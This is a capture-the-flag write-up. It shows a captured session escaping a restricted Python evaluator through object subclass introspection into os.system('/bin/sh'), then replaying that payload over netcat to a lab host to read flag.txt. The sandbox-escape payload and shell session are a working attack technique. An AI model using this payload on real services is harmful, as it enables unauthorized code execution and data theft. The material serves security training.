# Solution

In `something-fishy-pt1`, we followed a TCP stream in Wireshark to see this conversation.
```
>>> asdf
Unable to evaluate.
>>> 1+1
2
>>> print("a")
Unable to evaluate.
>>> f"{5*5}"
25
>>> type(1)
Unable to evaluate.
>>> ().__class__.__mro__
(<class 'tuple'>, <class 'object'>)
>>> ().__class__.__mro__[1].__subclasses__()
[<class 'type'>, [...], <class '_sitebuiltins._Helper'>]
>>> ().__class__.__mro__[1].__subclasses__()[120].load_module("os").system("/bin/sh")
/bin/sh: 0: can't access tty; job control turned off
# ls
important-docs	server.py
```
This would suggest that sending `().__class__.__mro__[1].__subclasses__()[120].load_module("os").system("/bin/sh")` to this service will give us a shell. Connecting to the given port we can try this out and quickly get the flag.
```
└─$ nc 192.168.64.5 3588
>>> ().__class__.__mro__[1].__subclasses__()[120].load_module("os").system("/bin/sh")
/bin/sh: 0: can't access tty; job control turned off
# ls
important-docs	server.py
# cd important-docs
# ls
'Doohickey 3.pdf'   SolarSnooper	  l8-b32-w0-s0-i0   l8-b32-w0-s0-i3
 Elbow.pdf	   'Thingamajig 15.pdf'   l8-b32-w0-s0-i1   l8-b32-w0-s0-i4
 Pendulum.pdf	    flag.txt		  l8-b32-w0-s0-i2
# cat flag.txt
disorientation{Ch3ck_7he_1nst4nt_r3pl4y!}
# 
```
